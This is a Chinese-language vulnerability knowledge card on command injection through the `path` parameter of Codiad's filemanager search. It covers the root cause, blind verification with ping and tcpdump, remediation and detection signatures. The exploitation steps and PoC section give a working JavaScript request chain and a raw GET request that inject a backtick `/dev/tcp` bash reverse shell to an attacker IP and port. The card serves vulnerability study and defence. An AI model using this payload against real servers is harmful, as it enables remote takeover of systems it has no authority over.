---
id: web-php-rce-codiad-filemanager-search-path-param-command-injection
title: Codiad 文件管理器搜索 path 参数只按路径过滤、未按 shell 参数严格转义：反引号命令替换盲注，回环 ping+tcpdump 验证后 /dev/tcp 反弹 shell
type: scenario
domain: web
path: web/php/rce
technique: codiad-filemanager-search-path-param-command-injection
tags:
- web
- php
- codiad
- command-injection
- rce
- shell-exec
- path-parameter
- backtick
- command-substitution
- reverse-shell
- incomplete-patch
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-22'
updated: '2026-12-22'
affected_versions: 所有版本
verification:
  verified_by: verifier-V1512
  verified_at: '2026-12-22T07:04:16+08:00'
  notes: 已对照原文核对：path 参数只按路径过滤、未按 shell 命令参数严格转义导致反引号命令替换；回环 tcpdump 抓 ICMP 验证无回显执行、get_current 取项目路径后 /dev/tcp 反弹 shell 的载荷与原文一致；原文明确写影响版本为所有版本，affected_versions 已按原文设置；截图未本地化，卡片不依赖图内独有细节；dedup_review 与同文件另一处注入卡的差异（参数、根因、载荷、验证方式）成立，非同链。
url: /docs/web/php/rce/web-php-rce-codiad-filemanager-search-path-param-command-injection/
draft: false
kb_aliases:
- Codiad RCE
- Codiad 命令执行
- Codiad 搜索 path 命令注入
- 路径过滤不等于 shell 转义
- 只按路径过滤未做命令参数转义
- path 参数 反引号命令替换
- Codiad 补丁不完整
---

## 一句话结论

Codiad 文件管理器的搜索功能（`components/filemanager/controller.php?action=search` → `class.filemanager.php`）把项目路径拼进 `shell_exec` 的 `find` 命令；开发者修复早先的命令注入时只把 `$_GET['path']` 当作“路径”过滤，没有按 shell 命令参数做严格转义，因此在 `path` 里放入反引号命令替换（如 `bash -c 'sh -i >&/dev/tcp/<ip>/<port> 0>&1'`）仍可执行任意命令；原文先借回环 `ping` + `tcpdump -i lo -X icmp` 确认无回显命令执行，再用 `project/controller.php?action=get_current` 取当前项目路径、在 filemanager search 的 `path` 后拼反引号载荷拿到反弹 shell。

## 原理

- **漏洞点**：`components/filemanager/class.filemanager.php`（filemanager 的搜索 action）。原文指出开发者的 patch“还是存在不完善的地方”，漏洞点依然是这个文件：经数据流分析，`$_GET['path']` 并没有被当作命令的参数进行严格过滤，只是“仅仅将其作为一个路径进行了过滤”。
- **为什么只按路径过滤还不够**：把输入当路径校验（判断它像不像一个目录/是否在项目内等）不会处理 shell 元字符；`path` 随后被拼进 `shell_exec` 执行的系统命令（原文 PoC 即 `components/filemanager/controller.php?action=search&path=<项目路径>...`）。只要拼接处未对 `path` 做 shell 转义/引号隔离，反引号、`$()`、分号等就能改变命令结构或触发命令替换。
- **反引号命令替换**：Unix shell 在解析命令行时，会先执行反引号 `` `cmd` `` 中的内容并把输出替换回原位置。把 `` `bash -c 'sh -i >&/dev/tcp/<ip>/<port> 0>&1'` `` 放在 `path` 末尾，服务端拼出的 `find -L ...` 命令在执行前就会先启动 bash 反向 shell（原文 JS 载荷里用 `%26` 表示 URL 编码后的 `&`）。
- **无回显怎么确认**：注入 `id` 后没有回显（命令输出不会返回页面），原文改用带外验证——在目标本机/可控环境执行 `tcpdump -i lo -X icmp` 监听回环网卡，再在注入中执行 `ping -c 1 127.0.0.1`，抓到 ICMP 流量即证明命令确实被执行。原文还给出通用的效果放大/带外验证思路：1) 通过网络流量（`nc`、icmp 等）观察回连；2) 通过 IO（让命令向可写目录/文件写数据，检测文件内容是否变化）。
- **拿到执行后**：既然可以执行系统命令，直接用反向 shell 命令即可获取目标服务器权限。原文载荷先用 `components/project/controller.php?action=get_current` 取当前项目路径 `data.path`，再把它作为 filemanager `action=search&path=` 的前缀、后面拼接反引号包裹的 bash `/dev/tcp` 反弹 shell 命令。
- **修复教训（原文总结）**：修漏洞不能只堵已存在的攻击向量，要从根本解决——本漏洞的成因是：1) 未将进入系统命令的参数做有效过滤；2) 收到报告后没有分析并过滤所有参数，只过滤了攻击向量里出现的那个参数。原文建议：凡可能传入系统命令的用户参数都要严格过滤；若所需 shell 命令本身不复杂，改用脚本语言自己实现，避免脚本语言与操作系统直接耦合（两者权限差距很大，易出问题）。
- **与同文件另一条注入的关系**：同一 `shell_exec('find -L ' . $this->path . ...)` 模板还有另一条路——`escapeshellarg()` 的结果被双引号包裹，双引号内反引号/`$()` 仍执行命令替换（见关联卡）。本卡则是 `path` 参数只做路径过滤、未做命令参数严格转义，属于补丁后仍残留的另一处注入面。
- **边界**：若目标版本已对 `path` 做严格白名单/shell 转义且不再拼进 shell 命令，本链不成立；非 Unix（cmd/powershell）语法不同。

## 触发条件

- 目标运行 Codiad（开源 PHP Web IDE）；可访问 `components/filemanager/controller.php` 的 `search` action，且 `path` 会被拼入服务端的系统命令（原文标注影响版本：所有版本）；
- `path` 参数只经过“路径”层面的过滤/校验，未按 shell 命令参数做转义或白名单，允许反引号等命令替换字符进入；
- 服务端经 shell 执行拼接命令（`shell_exec`/`exec`/`system` 等），目标有 bash/sh；
- 反弹 shell 需目标可访问攻击者 IP:port；无回显验证需能用回环 ICMP、网络回连或文件写入变化做带外确认。

## 利用步骤

1. 访问/登录 Codiad，使用文件管理器的搜索功能并抓包，确认请求形如 `components/filemanager/controller.php?action=search&path=<当前项目路径>&...`，且 `path` 会被带入服务端搜索命令。
2. 无回显验证：在 `path` 中插入执行 `ping -c 1 127.0.0.1` 的反引号载荷，同时在目标机器/可控环境用 `tcpdump -i lo -X icmp` 抓包；能看到 ICMP 报文即说明命令执行（直接注入 `id` 不会回显）。
3. 取项目路径：`GET components/project/controller.php?action=get_current`，从响应 `data.path` 取当前项目路径 `p`。
4. 发送反弹 shell 请求：`GET components/filemanager/controller.php?action=search&path=` + `p` + 反引号包裹的 `bash -c 'sh -i >&/dev/tcp/<ip>/<port> 0>&1'`（原文 JS 中 `&` 写作 `%26`），攻击机提前监听对应端口。
5. 收到反弹 shell 即取得服务器权限。
6. 修复：对进入系统命令的所有参数（不只已报攻击向量里的参数）统一严格过滤；`path` 应用白名单/realpath 校验后再以安全方式调用（避免拼接 shell 字符串），或改用脚本语言实现该功能。

## PoC

原文给出的反向 shell 请求链（JS；IP/端口用占位符，`%26` 为 `&` 的 URL 编码）：

```javascript
ip = "<attacker-ip>";
port = "<port>";
$.get("components/project/controller.php?action=get_current",
  function (d) {
    p = JSON.parse(d)['data']['path'];
    $.get("components/filemanager/controller.php?action=search&path="
          + p + "`bash -c 'sh -i %26>/dev/tcp/" + ip + "/" + port + " 0>%261'`",
      function (c) { console.log(c) });
  });
```

等效的请求形态（占位符）：

```text
GET /components/filemanager/controller.php?action=search&path=<当前项目路径>`bash -c 'sh -i >&/dev/tcp/<attacker-ip>/<port> 0>&1'` HTTP/1.1
```

原文的无回显验证步骤：

```text
tcpdump -i lo -X icmp      # 目标/可控环境抓回环 ICMP
ping -c 1 127.0.0.1        # 通过 path 里的反引号注入执行；抓到流量即命令执行
```

说明：原文对 `class.filemanager.php` 中 `path` 过滤与拼接的源码部分以截图给出（截图未随文提供），本卡依据原文文字描述与上述可执行载荷整理；原文截图显示 `ping` 流量被捕获并成功拿到反弹 shell。

## 变体与关联

- 关联 [[web-php-rce-escapeshellarg-wrapped-in-double-quotes-backtick-command-injection]]：同一 Codiad filemanager 搜索 `shell_exec` 的另一处注入——`search_file_type`/`$input` 经 `escapeshellarg()` 后又被双引号包裹，双引号内反引号/`$()` 仍做命令替换；本卡从 `$_GET['path']` 只做路径过滤、未按命令参数严格转义切入，两者参数与根因不同，可互为补丁前后的利用路径。
- 变体（无回显验证）：ICMP（`ping` + `tcpdump`）、网络回连（`nc`）、写文件后用读接口查看文件内容变化。
- 变体（反弹 shell 写法）：`bash -c` + `/dev/tcp` 重定向；bash 不存在时可换 `sh`、`nc`、`python` 等。
- 变体（同类根因）：任何“只做路径校验/过滤、未做 shell 转义”就拼进系统命令的参数（`find`、`grep` 的路径参数尤常见）。
- 边界：若补丁已对 `path` 做严格白名单/`escapeshellarg` 且不在可展开上下文，本链不成立；Windows 目标 shell 语义不同。

## 检测与防御

- **防御（原文）**：不要只过滤漏洞报告里出现的那个参数，要找出所有会传入系统命令的输入统一严格过滤/转义；能不用 shell 就用脚本语言实现同样功能，避免脚本语言与操作系统直接耦合；`path` 这类参数用白名单/realpath 校验后再以参数数组方式调用命令（不要拼接 shell 字符串）。
- **加固**：对用户参数做正确 `escapeshellarg`（且不要在外层套双引号）；限制 Web 进程权限与出网能力（防反弹 shell）；最小化 `find`/`grep` 的用户可控参数。
- **检测**：Web 访问日志中 `path`/查询参数出现反引号、`$(`、`/dev/tcp`、`bash -c`、`>&`、`%26` 等特征；`find -L` 参数异常长或带 shell 元字符；主机侧发现 Web 进程拉起 `sh -c`/`bash` 子进程或向非业务 IP 建连。
